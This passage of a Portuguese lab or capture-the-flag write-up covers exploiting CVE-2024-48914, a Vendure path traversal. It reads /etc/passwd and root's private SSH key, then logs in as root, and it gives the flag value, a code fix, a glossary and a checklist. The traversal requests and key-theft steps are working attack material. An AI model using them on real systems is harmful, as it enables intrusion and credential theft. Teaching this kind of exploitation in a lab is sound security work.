> ⚠️ O `chmod 600` abaixo altera permissões de um arquivo em `/tmp` — sem risco de perda de dados, mas obrigatório antes do SSH. Se omitido, o cliente SSH rejeita a chave.

```bash
chmod 600 /tmp/root_id_rsa
```

```bash
ssh -i /tmp/root_id_rsa -o StrictHostKeyChecking=no -o BatchMode=yes root@192.168.200.181
```

| Comando/Parâmetro | O que faz | Por que é necessário |
|-------------------|-----------|----------------------|
| `chmod 600 /tmp/root_id_rsa` | Define permissões do arquivo: somente o dono pode ler e escrever | O SSH recusa usar chaves privadas que outros usuários possam ler (proteção de segurança padrão do cliente SSH) |
| `ssh` | Cliente SSH | Protocolo de acesso remoto seguro |
| `-i /tmp/root_id_rsa` | Especifica o arquivo de identidade (chave privada) a usar | Sem isso, o SSH tentaria senhas ou chaves padrão em `~/.ssh/` |
| `-o StrictHostKeyChecking=no` | Aceita a chave do servidor sem perguntar | Evita a pergunta interativa "Are you sure you want to continue connecting?" em um primeiro acesso |
| `-o BatchMode=yes` | Modo não-interativo — falha se pedir senha | Garante que o SSH não trave esperando senha; se a chave não funcionar, falha imediatamente |
| `root@192.168.200.181` | Usuário `root` no IP do alvo | Usamos `root` porque lemos a chave de `/root/.ssh/id_rsa` |

> ⚠️ `StrictHostKeyChecking=no` desabilita uma proteção de segurança importante (verificação de fingerprint do servidor). Em ambiente de produção, nunca use isso. Em labs, é aceitável porque você controla o alvo.

**Saída real obtida:**

```
Warning: Permanently added '192.168.200.181' (ED25519) to the list of known hosts.
uid=0(root) gid=0(root) groups=0(root)
vendure
f262bc76c3f83dd3ec545f80f9968080
```

**O que observar:** `uid=0(root)` confirma acesso como root. O hostname é `vendure`. A flag está diretamente em `/root/proof.txt`.

---

## 9. Flag

**Localização:** `/root/proof.txt`
**Valor:** `f262bc76c3f83dd3ec545f80f9968080`

**Payload executado no alvo — não executar isoladamente no atacante:**
```
cat /root/proof.txt
```
> Este comando foi executado dentro da sessão SSH como root no servidor 192.168.200.181, não no terminal local do atacante.

---

## 10. Causa-raiz e correção

| Vulnerabilidade | Causa técnica | Correção |
|----------------|---------------|----------|
| **CVE-2024-48914 — Path Traversal no asset server** | O código faz `decodeURIComponent(req.path)` e retorna o resultado sem validar se ele contém `..` ou aponta para fora do diretório de assets | Atualizar para Vendure ≥ 3.0.5 ou ≥ 2.3.3. A correção adiciona `path.normalize()` + verificação de que o path resultante começa com o diretório de assets permitido |
| **Chave SSH do root acessível via traversal** | A chave privada `/root/.ssh/id_rsa` existia no servidor e foi exposta pela vuln acima | Remover chaves SSH desnecessárias, usar autenticação por senha forte + MFA para o root, ou desabilitar login SSH do root completamente |

**Como a correção resolve o problema:**

```typescript
// ANTES (vulnerável):
const decodedReqPath = decodeURIComponent(req.path);
return decodedReqPath;  // retorna /../../../etc/passwd sem validação

// DEPOIS (corrigido):
const decodedReqPath = path.normalize(decodeURIComponent(req.path));
if (!decodedReqPath.startsWith(this.assetUploadDir)) {
    throw new ForbiddenError(); // bloqueia acesso fora do diretório permitido
}
return decodedReqPath;
```

`path.normalize()` converte `/../etc/passwd` em `/etc/passwd`, e a verificação `startsWith(assetUploadDir)` garante que `/etc/passwd` não começa com `/app/vendure/assets/` — portanto rejeita a requisição.

---

## 11. Glossário

| Termo | Definição |
|-------|-----------|
| **Path traversal** | Técnica de ataque que usa `../` para navegar além do diretório permitido, acessando arquivos fora do escopo pretendido |
| **LFI (Local File Inclusion)** | Variante de path traversal onde o arquivo lido pode ser incluído/executado pelo servidor; neste caso temos LFI de leitura pura |
| **Asset server** | Componente de um framework web responsável por servir arquivos estáticos (imagens, documentos) via HTTP |
| **CVE (Common Vulnerabilities and Exposures)** | Sistema padronizado de identificação de vulnerabilidades; CVE-2024-48914 identifica especificamente esta vuln no Vendure |
| **decodeURIComponent** | Função JavaScript que decodifica caracteres URL-encoded: `%2e` → `.`, `%2f` → `/`, etc. |
| **path.normalize** | Função Node.js que resolve `..` e `.` em um path de filesystem; `path.normalize('/../etc')` = `/etc` |
| **Prepared request** | Requisição HTTP "pré-montada" em Python que permite manipular atributos baixo nível (como a URL) sem passar pelas validações automáticas da biblioteca `requests` |
| **OpenSSH private key** | Arquivo que contém a chave privada RSA ou ED25519 usada para autenticação SSH sem senha; começa com `-----BEGIN OPENSSH PRIVATE KEY-----` |
| **chmod 600** | Permissão Unix: somente o dono pode ler (`r`) e escrever (`w`) o arquivo; ninguém mais tem acesso |
| **StrictHostKeyChecking** | Configuração do cliente SSH que controla se ele verifica a fingerprint do servidor antes de conectar |
| **Node.js / Express** | Node.js é um runtime JavaScript para servidor; Express é o framework web mais popular para Node.js |
| **GraphQL** | Linguagem de query para APIs; o Vendure expõe seus dados via GraphQL em `/admin-api` e `/shop-api` |
| **NSE (Nmap Scripting Engine)** | Sistema de scripts do nmap que automatiza testes; `-sC` ativa os scripts padrão |
| **PoC (Proof of Concept)** | Código que demonstra que uma vulnerabilidade é explorável; não necessariamente um exploit completo para uso em produção |
| **requote_uri** | Função interna da biblioteca `requests` do Python que "limpa" URLs, removendo caracteres perigosos como `..` |
| **pip3 --break-system-packages** | Flag que força o pip a instalar pacotes mesmo em sistemas onde o Python é gerenciado pelo sistema operacional (Kali 2024+) |

---

## 12. Checklist — o que sempre observar neste tipo de alvo

- [ ] **Porta 3000 aberta?** → Node.js/Express → procurar frameworks específicos (Vendure, Strapi, NestJS)
- [ ] **Endpoint `/assets/` responde diferente de 404?** → asset server ativo → tentar path traversal
- [ ] **A resposta é "Resource not found" e não um JSON de erro?** → indica handler específico do asset plugin, não o 404 padrão do Express — é o asset server respondendo
- [ ] **O curl com `--path-as-is` falhou?** → usar Python com `prep.url = url` para evitar normalização
- [ ] **Primeiro tentar `../package.json`** → identifica versão e estrutura de diretórios antes de tentar files mais profundos
- [ ] **Variar a profundidade do traversal** → o número de `../` depende de onde o app está instalado no servidor; nunca assumir uma profundidade fixa
- [ ] **Confirmar com `/etc/passwd` antes de ir para `/root/.ssh/id_rsa`** → valida que o traversal funciona antes de testar o arquivo alvo
- [ ] **Verificar `/root/.ssh/id_rsa` antes de tentar escalação de privilégio tradicional** → se o app roda como root e expõe leitura de arquivo arbitrária, esta é a rota mais rápida
- [ ] **Verificar `chmod 600` na chave antes do SSH** → o cliente SSH recusa chaves com permissões abertas

---

## Cadeia de exploração resumida

```
[Reconhecimento]
nmap -p- → 22/tcp (SSH), 3000/tcp (Node.js)
nmap -p22,3000 -sC -sV → Express framework confirmado

[Enumeração]
GET /admin/     → painel Vendure ativo
GET /admin-api  → GraphQL API (400 esperado sem query)
GET /assets/    → "Resource not found" = asset plugin ativo

[Identificação de versão]
Python prep request → GET /assets/../../package.json
→ @vendure/asset-server-plugin: 3.0.4 (versão vulnerável)

[Pesquisa]
GitHub API → CVE-2024-48914 → EQSTLab/CVE-2024-48914 (PoC)
Mecanismo: decodeURIComponent(req.path) sem normalização

[Exploração — CVE-2024-48914]
Python prep request → GET /assets/../../../../etc/passwd → HTTP 200 (depth=3)
Python prep request → GET /assets/../../../../root/.ssh/id_rsa → HTTP 200
Chave salva em /tmp/root_id_rsa

[Acesso root]
chmod 600 /tmp/root_id_rsa
ssh -i /tmp/root_id_rsa root@192.168.200.181
→ uid=0(root) → cat /root/proof.txt → f262bc76c3f83dd3ec545f80f9968080
```
